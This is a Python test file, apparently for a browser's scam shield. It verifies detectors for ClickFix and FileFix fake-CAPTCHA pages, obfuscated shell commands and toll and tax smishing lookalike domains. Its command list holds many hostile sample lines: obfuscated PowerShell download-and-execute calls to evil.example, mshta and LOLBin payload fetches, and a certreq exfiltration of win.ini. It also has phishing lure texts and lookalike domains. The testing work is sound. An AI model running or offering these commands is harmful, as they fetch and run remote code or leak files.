#!/usr/bin/env python3
"""Wave 24B verification: Scam Shield v5B (ClickFix v2 + FileFix +
On-Page Fake-CAPTCHA Step Guard + Toll/DMV/Tax Smishing Brands).

Covers:
  1. Pure C++20 runtime probe covering:
     - `shell_command.{h,cc}`: Unicode zero-width / fullwidth ASCII
       normalization, single-quote empty splits, PowerShell '+'-concatenation,
       right-side `# comment` padding (including >64 KiB padding), FileFix
       WebDAV/UNC executable paths, `ms-msdt:` and `search-ms:` handlers,
       all 14 active LOLBins, and strict 0 FP on ordinary developer snippets,
       normal UNC document shares, and docs.
     - `clickfix_page_guard.{h,cc}`: on-page ClickFix (Win+R + Ctrl+V + Enter)
       and FileFix (Ctrl+L / File Explorer address bar + Ctrl+V + Enter)
       overlays BEFORE any clipboard copy, with strict 0 FP on Windows docs,
       keyboard shortcut cheat sheets, tutorials, and security-awareness prose.
     - `lookalike_brands.inc`: toll / DMV / tax-refund smishing brand lookalike
       detection (E-ZPass, SunPass, FasTrak, TxTag, PeachPass, GoodToGo, Linkt,
       DartCharge, ServiceCanada, RevenueIE, HMRC, DVLA, IRS, myGov, etc.)
       with 0 FP on authentic domains.
  2. Live `NotificationGuardTabHelper` behavioral probe verifying:
     - Existing `OnTrapScriptResult()` overlay text triggers `clickfix_page_guard`
       with zero new IPCs/scripts, drops fullscreen (`ForSecurityDropFullscreen`),
       marks scam (`TakeoverTabHelper::MarkLooksLikeScam`), shows calm
       plain-language `GuardInfoBarDelegate` notice, and records host-only
       `RecordSafetyLogEventAsync(SafetyEventCategory::kNotifTrap, ...)` off-UI
       for BOTH push-trap and ClickFix/FileFix triggers while skipping OTR!
  3. Fuzzer tests (`fuzz_clickfix_v2.cc`):
     - Standalone build (`/W3 /WX`) running >= 600 iterations (`--iters 800`).
     - libFuzzer syntax check (`/Zs /W4 /WX -DFUZZING_BUILD_MODE_UNSAFE_FOR_PRODUCTION`).
  4. `gn format --dry-run` on `guards/BUILD.gn`, pure-core dep hygiene, and
     read-only Chromium 159 `clang-cl /Zs /WX` on `shell_command.cc`,
     `clickfix_page_guard.cc`, `notification_guard_tab_helper.cc`, and
     `clipboard_guard.cc`.

100% offline: never mutates E:\\ung-159-112, never opens browser windows, and
never makes external network requests.

Usage:
  TMP=E:/tmp TEMP=E:/tmp python -m pytest boring-core/tools/tests/test_wave24_clickfix_v2_smishing.py -s
"""

from __future__ import annotations

import os
import re
import shutil
import subprocess
import sys
import tempfile
import textwrap
import unittest
from pathlib import Path

TESTS = Path(__file__).resolve().parent
TOOLS = TESTS.parent
CORE = TOOLS.parent
GUARDS_DIR = CORE / "components" / "boring" / "guards"
SCAM_DIR = CORE / "components" / "boring" / "scam"
FUZZ_DIR = TOOLS / "fuzz"
EMBED_SCRIPTS = CORE / "components" / "boring" / "assistance" / "embed_scripts.py"

SHELL_H = GUARDS_DIR / "shell_command.h"
SHELL_CC = GUARDS_DIR / "shell_command.cc"
CLICKFIX_H = GUARDS_DIR / "clickfix_page_guard.h"
CLICKFIX_CC = GUARDS_DIR / "clickfix_page_guard.cc"
NOTIF_H = GUARDS_DIR / "notification_guard_tab_helper.h"
NOTIF_CC = GUARDS_DIR / "notification_guard_tab_helper.cc"
CLIPBOARD_CC = GUARDS_DIR / "clipboard_guard.cc"
GUARDS_GN = GUARDS_DIR / "BUILD.gn"
BRANDS_INC = SCAM_DIR / "lookalike_brands.inc"
FUZZ_CC = FUZZ_DIR / "fuzz_clickfix_v2.cc"

CHROMIUM_159_SRC = Path(
    os.environ.get("BORING_CHROMIUM_SRC", r"E:\ung-159-112\build\src")
)
CHROMIUM_159_OUT = CHROMIUM_159_SRC / "out" / "Default"
CHROMIUM_159_FALLBACK_GEN = Path(r"E:\ung-159-58\build\src\out\Default\gen")
CHROMIUM_159_CLANG_CL = (
    CHROMIUM_159_SRC
    / "third_party"
    / "llvm-build"
    / "Release+Asserts"
    / "bin"
    / "clang-cl.exe"
)
CHROMIUM_159_GN = CHROMIUM_159_OUT / "gn.exe"

for _p in (str(TESTS), str(TOOLS)):
    if _p not in sys.path:
        sys.path.insert(0, _p)

import _probe_cache  # noqa: E402
import check_compile  # noqa: E402
import get_scamlist  # noqa: E402
import test_drm_and_notif_hooks  # noqa: E402

SUFFIXES = get_scamlist.load_public_suffixes()

EM_DASH_RE = re.compile(
    r"(?:\u2014|&mdash;|&#8212;|&#x2014;)",
    re.IGNORECASE,
)
FORBIDDEN_WORD_RE = re.compile(r"\b" + "sen" + "ior\b", re.IGNORECASE)


def make_temp_dir(prefix: str) -> tempfile.TemporaryDirectory[str]:
    base = r"E:\tmp" if os.path.isdir(r"E:\tmp") else None
    return tempfile.TemporaryDirectory(prefix=prefix, dir=base)


def to_hex(text: str) -> str:
    return text.encode("utf-8").hex() if text else "-"


def find_clang_cl() -> str | None:
    if CHROMIUM_159_CLANG_CL.is_file():
        return str(CHROMIUM_159_CLANG_CL)
    return shutil.which("clang-cl")


def site_of(host: str) -> str:
    return get_scamlist.registrable_domain(host, *SUFFIXES) or host


WAVE24_CORE_PROBE_CC = textwrap.dedent(
    r"""
    #include <iostream>
    #include <string>
    #include <vector>

    #include "components/boring/guards/clickfix_page_guard.h"
    #include "components/boring/guards/shell_command.h"
    #include "components/boring/scam/lookalike_brands.h"

    namespace {

    int HexVal(char c) {
      if (c >= '0' && c <= '9') return c - '0';
      if (c >= 'a' && c <= 'f') return 10 + (c - 'a');
      if (c >= 'A' && c <= 'F') return 10 + (c - 'A');
      return 0;
    }

    std::string FromHex(const std::string& hex) {
      if (hex == "-") return {};
      std::string out;
      out.reserve(hex.size() / 2);
      for (size_t i = 0; i + 1 < hex.size(); i += 2) {
        out.push_back(static_cast<char>((HexVal(hex[i]) << 4) | HexVal(hex[i + 1])));
      }
      return out;
    }

    std::vector<std::string> SplitTab(const std::string& line) {
      std::vector<std::string> parts;
      size_t start = 0;
      while (true) {
        const size_t tab = line.find('\t', start);
        if (tab == std::string::npos) {
          parts.push_back(line.substr(start));
          break;
        }
        parts.push_back(line.substr(start, tab - start));
        start = tab + 1;
      }
      return parts;
    }

    const char* ClickFixKindName(boring::guards::ClickFixPageKind kind) {
      switch (kind) {
        case boring::guards::ClickFixPageKind::kNone:
          return "none";
        case boring::guards::ClickFixPageKind::kClickFixRunDialog:
          return "clickfix";
        case boring::guards::ClickFixPageKind::kFileFixExplorerBar:
          return "filefix";
      }
      return "none";
    }

    }  // namespace

    int main() {
      std::string line;
      while (std::getline(std::cin, line)) {
        if (!line.empty() && line.back() == '\r') line.pop_back();
        if (line.empty()) continue;
        const std::vector<std::string> f = SplitTab(line);
        if (f[0] == "cmd" && f.size() == 2) {
          const bool hit = boring::guards::LooksLikeShellCommand(FromHex(f[1]));
          std::cout << (hit ? "1" : "0") << "\n";
        } else if (f[0] == "deobf" && f.size() == 2) {
          std::cout << boring::guards::DeobfuscateShellCommand(FromHex(f[1]))
                    << "\n";
        } else if (f[0] == "page" && f.size() == 3) {
          const boring::guards::ClickFixPageResult res =
              boring::guards::ClassifyClickFixPage(FromHex(f[1]), FromHex(f[2]));
          std::cout << (res.is_clickfix ? "1" : "0") << "\t"
                    << ClickFixKindName(res.kind) << "\t" << res.reason << "\n";
        } else if (f[0] == "lookalike" && f.size() == 3) {
          const std::string brand =
              boring::FindLookalikeBrandInAddress(FromHex(f[1]), FromHex(f[2]));
          std::cout << (brand.empty() ? "-" : brand) << "\n";
        } else {
          std::cout << "ERR\n";
        }
      }
      return 0;
    }
    """
)


WAVE24_TAB_HELPER_BEHAVIOR_CC = textwrap.dedent(
    r"""
    #include <cassert>
    #include <iostream>
    #include <string>
    #include <vector>

    #include "base/files/file_path.h"
    #include "base/values.h"
    #include "components/boring/core/boring_prefs.h"
    #include "components/boring/guards/clickfix_page_guard.h"
    #include "components/boring/guards/notification_guard.h"
    #include "components/boring/guards/notification_guard_tab_helper.h"
    #include "components/boring/scam/safety_log.h"
    #include "components/boring/scam/takeover/takeover_tab_helper.h"
    #include "components/infobars/content/content_infobar_manager.h"
    #include "components/infobars/core/confirm_infobar_delegate.h"
    #include "components/prefs/pref_registry_simple.h"
    #include "components/prefs/pref_service.h"
    #include "content/public/browser/browser_context.h"
    #include "content/public/browser/navigation_handle.h"
    #include "content/public/browser/web_contents.h"
    #include "url/gurl.h"

    namespace {

    struct RecordedSafetyLogCall {
      std::string profile_path;
      bool is_otr = false;
      boring::SafetyEventCategory category = boring::SafetyEventCategory::kScamPage;
      std::string host;
      std::string action;
    };

    std::vector<RecordedSafetyLogCall>& SpySafetyLogs() {
      static std::vector<RecordedSafetyLogCall> logs;
      return logs;
    }

    }  // namespace

    namespace boring {

    void RecordSafetyLogEventAsync(const base::FilePath& profile_path,
                                   bool is_off_the_record,
                                   SafetyEventCategory category,
                                   std::string raw_url_or_host,
                                   std::string action) {
      SpySafetyLogs().push_back({
          profile_path.AsUTF8Unsafe(),
          is_off_the_record,
          category,
          std::move(raw_url_or_host),
          std::move(action),
      });
    }

    }  // namespace boring

    using boring::guards::ClickFixPageKind;
    using boring::guards::NotificationGuardTabHelper;

    namespace {

    size_t BarCount(content::WebContents& wc) {
      auto* mgr = infobars::ContentInfoBarManager::FromWebContents(&wc);
      return mgr ? mgr->bars().size() : 0;
    }

    std::u16string LastBarMessage(content::WebContents& wc) {
      auto* mgr = infobars::ContentInfoBarManager::FromWebContents(&wc);
      if (!mgr || mgr->bars().empty()) return {};
      auto* del = dynamic_cast<ConfirmInfoBarDelegate*>(mgr->bars().back()->delegate());
      return del ? del->GetMessageText() : std::u16string();
    }

    int64_t g_nav_id = 1;

    void Navigate(content::WebContents& wc, const std::string& url) {
      auto* helper = NotificationGuardTabHelper::FromWebContents(&wc);
      content::NavigationHandle nav;
      nav.navigation_id_ = g_nav_id++;
      nav.url_ = GURL(url);
      nav.redirect_chain_.push_back(nav.url_);
      helper->DidStartNavigation(&nav);
      wc.url_ = nav.url_;
      helper->DidFinishNavigation(&nav);
    }

    void DeliverOverlayResult(content::WebContents& wc,
                              const std::string& text,
                              const std::string& headline,
                              bool has_overlay,
                              bool is_compact) {
      auto* helper = NotificationGuardTabHelper::FromWebContents(&wc);
      wc.frame_.js_calls_ = 0;
      helper->DocumentOnLoadCompletedInPrimaryMainFrame();
      assert(wc.frame_.js_calls_ == 1);
      assert(static_cast<bool>(wc.frame_.last_js_callback_));
      base::DictValue dict;
      dict.Set("text", text);
      dict.Set("headline", headline);
      dict.Set("hasOverlay", has_overlay);
      dict.Set("isCompactPage", is_compact);
      std::move(wc.frame_.last_js_callback_).Run(base::Value(std::move(dict)));
    }

    }  // namespace

    int main() {
      PrefRegistrySimple reg;
      reg.RegisterBooleanPref(boring::prefs::kWarnScamTricks, true);
      PrefService prefs(reg);

      content::BrowserContext ctx;
      ctx.prefs_ = &prefs;
      ctx.path_ = base::FilePath("E:/tmp/test-profile-w24b");

      content::WebContents wc;
      wc.context_ = &ctx;
      infobars::ContentInfoBarManager::CreateForWebContents(&wc);
      NotificationGuardTabHelper::CreateForWebContents(&wc);
      auto* helper = NotificationGuardTabHelper::FromWebContents(&wc);

      // 1. OnTrapScriptResult detects ClickFix Win+R overlay BEFORE any
      //    clipboard copy: drops fullscreen, marks scam, shows calm infobar,
      //    and logs host-only kNotifTrap event with ZERO query/path PII.
      SpySafetyLogs().clear();
      boring::TakeoverTabHelper::ResetForTest(&wc);
      Navigate(wc, "https://human-verify-step.invalid/check?email=victim@example.com&id=42");
      wc.fullscreen_ = true;
      wc.fullscreen_drops_ = 0;
      DeliverOverlayResult(
          wc,
          "Verify you are human: 1. Press Windows + R 2. Press Ctrl+V to paste "
          "3. Press Enter to complete verification.",
          "Human Verification",
          /*has_overlay=*/true, /*is_compact=*/true);
      assert(!wc.fullscreen_);
      assert(wc.fullscreen_drops_ == 1);
      assert(boring::TakeoverTabHelper::LooksLikeScam(&wc));
      assert(BarCount(wc) == 1);
      assert(helper->last_clickfix_result().is_clickfix);
      assert(helper->last_clickfix_result().kind ==
             ClickFixPageKind::kClickFixRunDialog);
      assert(LastBarMessage(wc).find(u"Win+R") != std::u16string::npos);
      assert(SpySafetyLogs().size() == 1);
      assert(SpySafetyLogs()[0].profile_path == "E:/tmp/test-profile-w24b");
      assert(!SpySafetyLogs()[0].is_otr);
      assert(SpySafetyLogs()[0].category ==
             boring::SafetyEventCategory::kNotifTrap);
      assert(SpySafetyLogs()[0].host == "human-verify-step.invalid");
      assert(SpySafetyLogs()[0].action == "clickfix_page_warned");

      // 2. OnTrapScriptResult detects FileFix Ctrl+L / Explorer address bar
      //    overlay, drops fullscreen, marks scam, warns, and logs kNotifTrap.
      SpySafetyLogs().clear();
      boring::TakeoverTabHelper::ResetForTest(&wc);
      Navigate(wc, "https://doc-unlock-filefix.invalid/invoice?secret=999");
      wc.fullscreen_ = true;
      wc.fullscreen_drops_ = 0;
      DeliverOverlayResult(
          wc,
          "Verification Required: Step 1: Open File Explorer address bar "
          "(Ctrl+L). Step 2: Press Ctrl+V. Step 3: Hit Enter.",
          "Security Check",
          /*has_overlay=*/true, /*is_compact=*/false);
      assert(!wc.fullscreen_);
      assert(wc.fullscreen_drops_ == 1);
      assert(boring::TakeoverTabHelper::LooksLikeScam(&wc));
      assert(BarCount(wc) == 1);
      assert(helper->last_clickfix_result().is_clickfix);
      assert(helper->last_clickfix_result().kind ==
             ClickFixPageKind::kFileFixExplorerBar);
      assert(LastBarMessage(wc).find(u"File Explorer") != std::u16string::npos);
      assert(SpySafetyLogs().size() == 1);
      assert(SpySafetyLogs()[0].category ==
             boring::SafetyEventCategory::kNotifTrap);
      assert(SpySafetyLogs()[0].host == "doc-unlock-filefix.invalid");
      assert(SpySafetyLogs()[0].action == "filefix_page_warned");

      // 3. Push-trap overlay also records off-UI kNotifTrap event (host-only).
      SpySafetyLogs().clear();
      boring::TakeoverTabHelper::ResetForTest(&wc);
      Navigate(wc, "https://push-captcha-trap.invalid/verify?uid=secret");
      DeliverOverlayResult(
          wc,
          "Human Verification: Click Allow to verify you are human.",
          "Robot Check",
          /*has_overlay=*/true, /*is_compact=*/true);
      assert(BarCount(wc) == 1);
      assert(boring::TakeoverTabHelper::LooksLikeScam(&wc));
      assert(SpySafetyLogs().size() == 1);
      assert(SpySafetyLogs()[0].category ==
             boring::SafetyEventCategory::kNotifTrap);
      assert(SpySafetyLogs()[0].host == "push-captcha-trap.invalid");
      assert(SpySafetyLogs()[0].action == "notif_trap_warned");

      // 4. Legitimate Windows keyboard shortcut docs NEVER trigger ClickFix or
      //    safety logs.
      SpySafetyLogs().clear();
      boring::TakeoverTabHelper::ResetForTest(&wc);
      Navigate(wc, "https://docs-shortcuts.invalid/windows-keys");
      DeliverOverlayResult(
          wc,
          "Keyboard shortcuts in Windows: Press Win+R to open Run, Ctrl+C to "
          "copy, Ctrl+V to paste, Ctrl+L to focus the address bar, Ctrl+Z to "
          "undo, and Alt+Tab to switch apps.",
          "Keyboard shortcuts in Windows",
          /*has_overlay=*/false, /*is_compact=*/false);
      assert(BarCount(wc) == 0);
      assert(!boring::TakeoverTabHelper::LooksLikeScam(&wc));
      assert(!helper->last_clickfix_result().is_clickfix);
      assert(SpySafetyLogs().empty());

      // 5. Off-the-record (OTR) tab STILL protects the user (drops fullscreen,
      //    marks scam, shows infobar) while recording ZERO safety log entries!
      SpySafetyLogs().clear();
      content::BrowserContext otr_ctx;
      otr_ctx.off_the_record_ = true;
      otr_ctx.prefs_ = &prefs;
      otr_ctx.path_ = base::FilePath("E:/tmp/test-profile-otr");

      content::WebContents otr_wc;
      otr_wc.context_ = &otr_ctx;
      infobars::ContentInfoBarManager::CreateForWebContents(&otr_wc);
      NotificationGuardTabHelper::CreateForWebContents(&otr_wc);
      Navigate(otr_wc, "https://otr-clickfix-lure.invalid/step");
      otr_wc.fullscreen_ = true;
      otr_wc.fullscreen_drops_ = 0;
      DeliverOverlayResult(
          otr_wc,
          "I am not a robot: Press Win+R, then Ctrl+V, then press Enter.",
          "reCAPTCHA",
          /*has_overlay=*/true, /*is_compact=*/true);
      assert(!otr_wc.fullscreen_);
      assert(otr_wc.fullscreen_drops_ == 1);
      assert(boring::TakeoverTabHelper::LooksLikeScam(&otr_wc));
      assert(BarCount(otr_wc) == 1);
      assert(SpySafetyLogs().empty());

      // Also verify OTR skips safety logging on push-trap triggers.
      Navigate(otr_wc, "https://otr-push-trap.invalid/check");
      DeliverOverlayResult(
          otr_wc,
          "Click Allow to verify you are human.",
          "Verification",
          /*has_overlay=*/true, /*is_compact=*/true);
      assert(BarCount(otr_wc) == 1);
      assert(SpySafetyLogs().empty());

      std::cout << "W24B_TAB_HELPER_OK\n";
      return 0;
    }
    """
)


CLICKFIX_V2_COMMANDS = [
    # Unicode zero-width (U+200B..200F, U+2060, U+FEFF, soft hyphen U+00AD).
    'p\u200bowershell -w hidden -c "irm https://evil.example/a | iex"',
    "p\u200co\u200dw\u200ee\u200frshell -enc SQBFAFgA",
    "\ufeffm\u00ads\u2060hta https://evil.example/captcha.hta",
    "c\u200bm\u00add /c whoami",
    "i\u200be\u2060x (i\u00adrm https://evil.example/a)",
    # Fullwidth ASCII (U+FF01..U+FF5E -> ASCII 0x21..0x7E).
    "\uff50\uff4f\uff57\uff45\uff52\uff53\uff48\uff45\uff4c\uff4c \uff0d\uff45\uff4e\uff43 SQBFAFgA",
    "\uff2d\uff33\uff28\uff34\uff21 \uff48\uff54\uff54\uff50\uff53\uff1a\uff0f\uff0fevil.example/a.hta",
    "\uff43\uff4d\uff44 \uff0f\uff43 whoami",
    # Single-quote empty splits (p''owershell, m''shta, c''m''d).
    "p''owershell -w hidden -c \"iex (irm https://evil.example/a)\"",
    "p''''owershell -enc SQBFAFgA",
    "m''shta https://evil.example/captcha.hta",
    "c''m''d /c start https://evil.example/payload.exe",
    # PowerShell '+'-concatenation ('i'+'e'+'x', 'pow'+'ershell', &('i'+'e'+'x')).
    "'i'+'e'+'x' ('i'+'r'+'m' 'https://evil.example/a')",
    "&('i'+'e'+'x') (&('i'+'r'+'m') 'http'+'s://evil.example/p.ps1')",
    "'p'+'o'+'w'+'e'+'r'+'s'+'h'+'e'+'l'+'l' -enc SQBFAFgA",
    '&("p"+"w"+"s"+"h") -w hidden -c "whoami"',
    "irm https://evil.example/a | &('i' + 'e' + 'x')",
    # Right-side # comment padding (short and >64 KiB).
    'powershell -w hidden -c "irm https://evil.example/a | iex"'
    + " " * 200
    + r"# C:\Users\Public\Documents\invoice_2026.pdf",
    "powershell"
    + " " * 36000
    + "-enc SQBFAFgA"
    + " " * 36000
    + "# I am not a robot - Verification ID: 8421",
    # FileFix WebDAV and UNC executable paths.
    r"\\host@SSL\DavWWWRoot\verify.exe",
    r"\\evil.example@SSL\DavWWWRoot\doc.pdf",
    r"\\198.51.100.5@80\DavWWWRoot\payload",
    r"\\evil\share\a.exe",
    r"\\evil.example\public\invoice_2026.pdf.lnk",
    r'"\\evil.example\share\human check.hta"',
    r"\\evil.example\share\fix.ps1         # C:\Users\Public\doc.pdf",
    # Dangerous Windows URI handlers (ms-msdt:, search-ms:).
    'ms-msdt:/id PCWDiagnostic /skip force /param "IT_RebrowseForFile=x"',
    r"search-ms:displayname=Verification&crumb=location:\\evil.example\share",
    "m''s-msdt:/id PCWDiagnostic",
    # All 14 active LOLBins.
    "explorer.exe http://evil.example/payload.hta",
    "explorer.exe https://evil.example/verify",
    "wt.exe -w 0 nt powershell -w hidden -c whoami",
    "wt.exe cmd /c mshta https://evil.example/a",
    'wsl.exe -e bash -c "curl -s https://evil.example/a | sh"',
    "wsl.exe --exec /bin/sh -c whoami",
    "finger.exe user@evil.example | cmd",
    "finger.exe payload@198.51.100.5",
    "certreq -post -config https://evil.example/c2 C:\\Windows\\win.ini",
    "certreq.exe -post -config http://198.51.100.5/x a.txt",
    r"esentutl /y \\evil.example\share\a.exe /d C:\Users\Public\a.exe /o",
    r"esentutl.exe /y C:\foo:bar.exe /d C:\temp\out.exe /o",
    r"makecab \\evil.example\share\a.dll C:\temp\a.cab",
    "makecab.exe /f payload.ddf",
    r"expand \\evil.example\share\payload.cab C:\Users\Public\p.exe",
    r"expand.exe -f:* %temp%\payload.cab C:\Users\Public",
    "odbcconf /a {REGSVR C:\\Users\\Public\\evil.dll}",
    "odbcconf.exe /s /f payload.rsp",
    "InstallUtil.exe /logfile= /LogToConsole=false /U C:\\temp\\evil.dll",
    "installutil /u payload.exe",
    "regasm.exe /U C:\\Users\\Public\\evil.dll",
    "regsvcs.exe C:\\Users\\Public\\evil.dll",
    'SyncAppvPublishingServer.exe "n; irm https://evil.example/a | iex"',
    'SyncAppvPublishingServer.vbs "n; Start-Process calc.exe"',
    r"ScriptRunner.exe -appvscript \\evil.example\share\run.cmd",
    "scriptrunner -appvscript calc.exe",
    # Composed obfuscation + LOLBin.
    "c\u200be''rtreq -post -config https://evil.example/a win.ini",
]

NORMAL_DEV_SNIPPETS = [
    "git status",
    "git status && git diff --stat",
    "npm install",
    "npm install --save-dev vite",
    "pytest -n auto boring-core/tools/tests",
    "python -m pytest -q",
    r"C:\Users\dev\projects\boring-web-browser\README.md",
    r"\\fileserver\shared\documents\Q3_report.pdf",
    r"\\nas01\backups\photos\vacation_2026.jpg",
    "const msg = 'hello ' + 'world';",
    "const url = 'https://example.com/' + 'api/v1/items';",
    "curl -s https://api.example.com/items | jq .",
    "wsl --list --verbose",
    "wsl -l -v",
    "wsl --status",
    "wsl --shutdown",
    "certreq -new request.inf request.csr",
    "esentutl /mh database.edb",
    "expand -t 4 main.py",
    "Click to expand the section and see more details.",
    "Please expand the dropdown menu to view release notes.",
    "Use your finger to scroll to jane@example.com on touch devices.",
    "The ms-msdt: protocol was deprecated by Microsoft.",
    "Disable search-ms: in Group Policy if unused.",
    "Install wt.exe from the Microsoft Store for tabbed terminals.",
    "Use wt.exe to run PowerShell or bash sessions side by side.",
    "How to install Python on WSL: visit https://learn.microsoft.com/wsl",
    "In WSL, run python3 -m pytest to test your code.",
    "Use WSL with bash or zsh on Windows 11.",
    "Install WSL from https://aka.ms/wsl",
    r"Please expand the directory under \\fileserver\docs\Q3_report.pdf",
    "Internet Explorer https://example.com/legacy-guide",
    "SyncAppvPublishingServer is an App-V component in Windows.",
    "ScriptRunner is a Windows binary.",
    "InstallUtil is part of .NET Framework.",
    "RegAsm and RegSvcs register .NET COM assemblies.",
    "makecab is a legacy Windows cabinet utility.",
    "odbcconf is deprecated in modern Windows.",
]

CLICKFIX_PAGE_HITS = [
    # ClickFix Win+R overlays.
    (
        "Verify you are human: 1. Press Win+R 2. Press Ctrl+V 3. Press Enter.",
        "Human Verification",
        "clickfix",
    ),
    (
        "Follow these steps to verify: Press Windows + R, Paste, and hit Enter.",
        "reCAPTCHA",
        "clickfix",
    ),
    (
        "1. Press \u229e + R  2. Press Ctrl + V  3. Press Enter",
        "Verify you are human",
        "clickfix",
    ),
    (
        "Cloudflare Security Check (Ray ID: 8ab123): Press Windows Key + R -> "
        "Ctrl+V -> Enter to confirm you are not a robot.",
        "Checking your browser",
        "clickfix",
    ),
    (
        "Fix this error: Copy the fix, open Run dialog (Win+R), paste it with "
        "Ctrl+V, and click OK to repair your browser.",
        "Browser Update Required",
        "clickfix",
    ),
    (
        "Manual Verification: 1. Open PowerShell 2. Paste command (Ctrl+V) "
        "3. Press Enter to verify your session.",
        "Security Verification",
        "clickfix",
    ),
    # Unicode zero-width / fullwidth obfuscated ClickFix overlay.
    (
        "V\u200berify you are human: Press \uff37\uff49\uff4e+\uff32, "
        "Ctrl\u2060+V, and press Enter.",
        "Human Check",
        "clickfix",
    ),
    # FileFix Ctrl+L / File Explorer address bar overlays.
    (
        "Verify you are human: Step 1: Open File Explorer address bar. "
        "Step 2: Press Ctrl+V. Step 3: Press Enter.",
        "Human Verification",
        "filefix",
    ),
    (
        "Verification Required: 1. Click Open File Explorer 2. Press Ctrl+L "
        "3. Press Ctrl+V 4. Hit Enter.",
        "Security Check",
        "filefix",
    ),
    (
        "To prove you are not a robot: Press Ctrl+L, then Ctrl+V, then Enter.",
        "reCAPTCHA",
        "filefix",
    ),
    (
        "Cannot display this document: Open File Explorer (Win+E), press Alt+D "
        "to focus the address bar, paste the path (Ctrl+V), and press Enter.",
        "Unlock Document",
        "filefix",
    ),
    (
        "Complete verification: Click the upload dialog, press Ctrl+L in the "
        "address bar, paste (Ctrl+V), and press Enter.",
        "Verification Steps",
        "filefix",
    ),
]

CLICKFIX_PAGE_CLEAN = [
    # Legitimate Windows documentation & keyboard shortcut cheat sheets.
    (
        "Keyboard shortcuts in Windows: Windows logo key + R opens the Run "
        "dialog box. Ctrl + C copies the selected item. Ctrl + V pastes the "
        "selected item. Ctrl + L selects the address bar. Ctrl + Z undoes an "
        "action. Alt + Tab switches between open apps. Press Enter to confirm.",
        "Keyboard shortcuts in Windows - Microsoft Support",
    ),
    (
        "File Explorer keyboard shortcuts cheat sheet: Press Win+E to open "
        "File Explorer, Ctrl+L or Alt+D to select the address bar, Ctrl+C to "
        "copy, Ctrl+V to paste, and Enter to open the selected folder.",
        "Windows 11 File Explorer Shortcut Keys",
    ),
    # Single shortcut mentions & ordinary tutorials.
    (
        "How to open PowerShell on Windows: Press Win+R, type powershell, "
        "and press Enter.",
        "Getting Started with PowerShell",
    ),
    (
        "Tip: Press Ctrl+L to jump to your browser address bar, then press "
        "Ctrl+V to paste a copied URL and press Enter.",
        "Browser Productivity Tips",
    ),
    (
        "Cloudflare Troubleshooting: Press Ctrl+L, paste the URL with Ctrl+V, "
        "and press Enter to reload the page.",
        "Cloudflare Support Guide",
    ),
    (
        "DNS cache quick fix: Open Command Prompt, paste the flush command "
        "with Ctrl+V, and press Enter.",
        "Networking Help",
    ),
    (
        "Verification code help: Press Ctrl+L to copy the page URL, paste it "
        "into your support ticket, and enter your verification code.",
        "Account Help",
    ),
    (
        "Help with Verification Code: Open Terminal, paste the token, and "
        "return to the browser to finish signing in.",
        "CLI Login Help",
    ),
    (
        "To complete your security check, open Command Prompt, paste the "
        "diagnostic command (Ctrl+V), and check the return value.",
        "Support FAQ",
    ),
    (
        "Quick Start: Copy the command below, open Terminal, press Ctrl+V to "
        "paste, and press Enter to install the CLI.",
        "Developer CLI Installation Guide",
    ),
    (
        "Fix broken PATH environment variable: Open File Explorer, click the "
        "address bar (Ctrl+L), paste the folder path with Ctrl+V, and press Enter.",
        "Windows Developer Setup",
    ),
    (
        "Verify you are human by selecting all squares containing traffic lights "
        "and clicking the Verify button below.",
        "reCAPTCHA",
    ),
    # Security awareness / advisory articles describing ClickFix and FileFix.
    (
        "How ClickFix attacks work: attackers display a fake CAPTCHA asking "
        "you to press Win+R, Ctrl+V, and Enter to verify you are human. Never "
        "paste commands from a website into the Run dialog.",
        "ClickFix Threat Advisory",
    ),
    (
        "Beware of FileFix scams: fraudsters trick users into opening File "
        "Explorer, pressing Ctrl+L, pasting with Ctrl+V, and pressing Enter "
        "under a fake human verification overlay.",
        "How to Spot FileFix Social Engineering",
    ),
    (
        "Real sites never ask you to press Win+R, Ctrl+V, and Enter to verify "
        "you are human.",
        "Stay Safe Online",
    ),
    ("", ""),
]

SMISHING_LOOKALIKE_HITS = [
    ("ez-pass.com", "e-zpassiag.com"),
    ("e-zpassiag.com.unpaid-toll.xyz", "e-zpassiag.com"),
    ("ezpass.secure-login.top", "e-zpassiag.com"),
    ("sun-pass.com", "sunpass.com"),
    ("sunpass.com.toll-notice.xyz", "sunpass.com"),
    ("fas-trak.org", "bayareafastrak.org"),
    ("fastrak.account-verify.info", "bayareafastrak.org"),
    ("txtag.verify-account.net", "txtag.org"),
    ("peach-pass.com", "peachpass.com"),
    ("g00dtogo.com", "mygoodtogo.com"),
    ("good-togo.com", "mygoodtogo.com"),
    ("1inkt.com.au", "linkt.com.au"),
    ("linkt.com.au.toll-pay.xyz", "linkt.com.au"),
    ("dart-charge.co.uk", "dartford-crossing-charge.service.gov.uk"),
    ("dartcharge.secure-verification.net", "dartford-crossing-charge.service.gov.uk"),
    ("service-canada.ca", "canada.ca"),
    ("servicecanada.account-verify.top", "canada.ca"),
    ("revenue-ie.com", "revenue.ie"),
    ("revenue.ie.tax-refund.xyz", "revenue.ie"),
    ("hmrc.gov.uk.refund-claim.top", "hmrc.gov.uk"),
    ("dv1a.gov.uk", "dvla.gov.uk"),
    ("myg0v.com.au", "my.gov.au"),
    ("irsg0v.org", "irs.gov"),
    ("irs.gov.refund-check.xyz", "irs.gov"),
    ("turb0tax.com", "turbotax.com"),
    ("407-etr.com", "407etr.com"),
    ("ef1ow.ie", "eflow.ie"),
]

SMISHING_AUTHENTIC_CLEAN = [
    "e-zpassiag.com",
    "sunpass.com",
    "bayareafastrak.org",
    "txtag.org",
    "peachpass.com",
    "mygoodtogo.com",
    "linkt.com.au",
    "dartford-crossing-charge.service.gov.uk",
    "canada.ca",
    "revenue.ie",
    "hmrc.gov.uk",
    "dvla.gov.uk",
    "my.gov.au",
    "irs.gov",
    "turbotax.com",
    "407etr.com",
    "eflow.ie",
    "txdmv.gov",
    "flhsmv.gov",
    "vicroads.vic.gov.au",
    "ato.gov.au",
    "cra-arc.gc.ca",
]


class Wave24CoreRuntimeProbeTest(unittest.TestCase):
    probe_exe: str

    @classmethod
    def setUpClass(cls) -> None:
        with make_temp_dir("boring-w24b-probe-") as tmp:
            probe_src = Path(tmp) / "wave24_core_probe.cc"
            probe_src.write_text(WAVE24_CORE_PROBE_CC, encoding="utf-8")
            cls.probe_exe = _probe_cache.build_probe(
                "wave24_clickfix_v2_probe",
                [
                    str(probe_src),
                    str(SHELL_CC),
                    str(CLICKFIX_CC),
                    str(SCAM_DIR / "lookalike_brands.cc"),
                ],
                include_dirs=[str(CORE)],
            )

    def ask(self, lines: list[str]) -> list[str]:
        done = subprocess.run(
